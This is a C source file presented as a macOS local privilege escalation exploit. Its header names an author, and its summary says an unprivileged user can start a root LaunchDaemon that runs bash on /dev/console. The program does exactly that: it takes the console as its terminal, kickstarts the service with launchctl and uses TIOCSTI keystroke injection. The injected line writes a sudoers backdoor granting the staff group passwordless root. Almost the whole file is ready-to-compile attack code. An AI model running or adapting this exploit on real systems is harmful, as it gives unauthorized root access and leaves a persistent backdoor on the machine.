//                          /\  .-----.  /\
//                         //\\/       \//\\
//                         |/\|    0    |/\|
//                         //\\\;-----;///\\
//                        //  \/   .   \/  \\
//                       (| ,-_|coiffeur|_-, |)
//                         //`__\.-.-./__`\\
//                        // /.-(     )-.\ \\
//                       (\ |)   '   '   (| /)
//                          (|           |)
//                          \)           (/
// Title:     Local Privilege Escalation for macOS
// Author:    Frederick Kaludis aka @Coiffeur0x90
// Summary:   An unprivileged console user can start the root LaunchDaemon
//            com.apple.xpc.uscwoap, which launches bash as root with
//            /dev/console as its input. Because the user controls that
//            console, they can inject shell commands using ioctl TIOCSTI.
//            The root shell executes them, allowing LPE.
//
// Compile:   clang -Wall -Wextra -Werror -O2 -o uscwoaPWN uscwoaPWN.c
// Run:       ./uscwoaPWN

#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/wait.h>

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <termios.h>
#include <unistd.h>

static const char *const service = "system/com.apple.xpc.uscwoap";
static const char *const target = "/etc/sudoers.d/backdoor";
static const char command[] = "echo '%staff ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/backdoor ;\n";

static int inject(const int fd, const char *text) {
    for (size_t i = 0; text[i] != '\0'; i++) {
        char byte = text[i];
        if (ioctl(fd, TIOCSTI, &byte) == -1) {
            fprintf(stderr, "[x] TIOCSTI failed at byte %zu: %s\n", i, strerror(errno));
            return -1;
        }
    }
    return 0;
}

static int run_child(void) {
    printf("[*] Starting exploit...\n");
    if (setsid() == -1) {
        perror("setsid");
        return 2;
    }

    int console = open("/dev/console", O_RDWR | O_NONBLOCK);
    if (console == -1) {
        perror("open /dev/console");
        return 3;
    }

    int zero = 0;
    if (ioctl(console, TIOCSCTTY, &zero) == -1) {
        perror("TIOCSCTTY");
        close(console);
        return 4;
    }
    if (tcgetsid(console) != getsid(0) || tcgetpgrp(console) != getpgrp()) {
        fprintf(stderr, "[x] Did not acquire /dev/console as controlling tty.\n");
        close(console);
        return 5;
    }

    pid_t launcher = fork();
    if (launcher == -1) {
        perror("fork launchctl");
        close(console);
        return 6;
    }
    if (launcher == 0) {
        execl("/bin/launchctl", "launchctl", "kickstart", "-k", "-p", service, (char *)NULL);
        _exit(127);
    }

    int launch_status = 0;
    if (waitpid(launcher, &launch_status, 0) == -1 ||
        !WIFEXITED(launch_status) || WEXITSTATUS(launch_status) != 0) {
        fprintf(stderr, "[x] launchctl kickstart failed (status 0x%x).\n", launch_status);
        close(console);
        return 7;
    }

    usleep(100000);
    if (inject(console, command) == -1) {
        close(console);
        return 8;
    }

    for (int i = 0; i < 1000; i++) {
        struct stat st;
        if (lstat(target, &st) == 0) {
            printf("[+] Proof created %s (uid=%u gid=%u mode=%04o size=%lld).\n", target,
                   st.st_uid, st.st_gid, st.st_mode & 07777,
                   (long long)st.st_size);
            printf("[+] Exploit succeeded.\n");
            close(console);
            return st.st_uid == 0 ? 0 : 9;
        }
        usleep(10000);
    }

    fprintf(stderr, "[x] Proof file did not appear.\n");
    close(console);
    return 10;
}

int main(void) {
    pid_t child = fork();
    if (child == -1) {
        perror("fork");
        return 1;
    }
    if (child == 0)
        _exit(run_child());

    int status = 0;
    if (waitpid(child, &status, 0) == -1) {
        perror("waitpid");
        return 1;
    }
    if (!WIFEXITED(status))
        return 128 + WTERMSIG(status);
    return WEXITSTATUS(status);
}
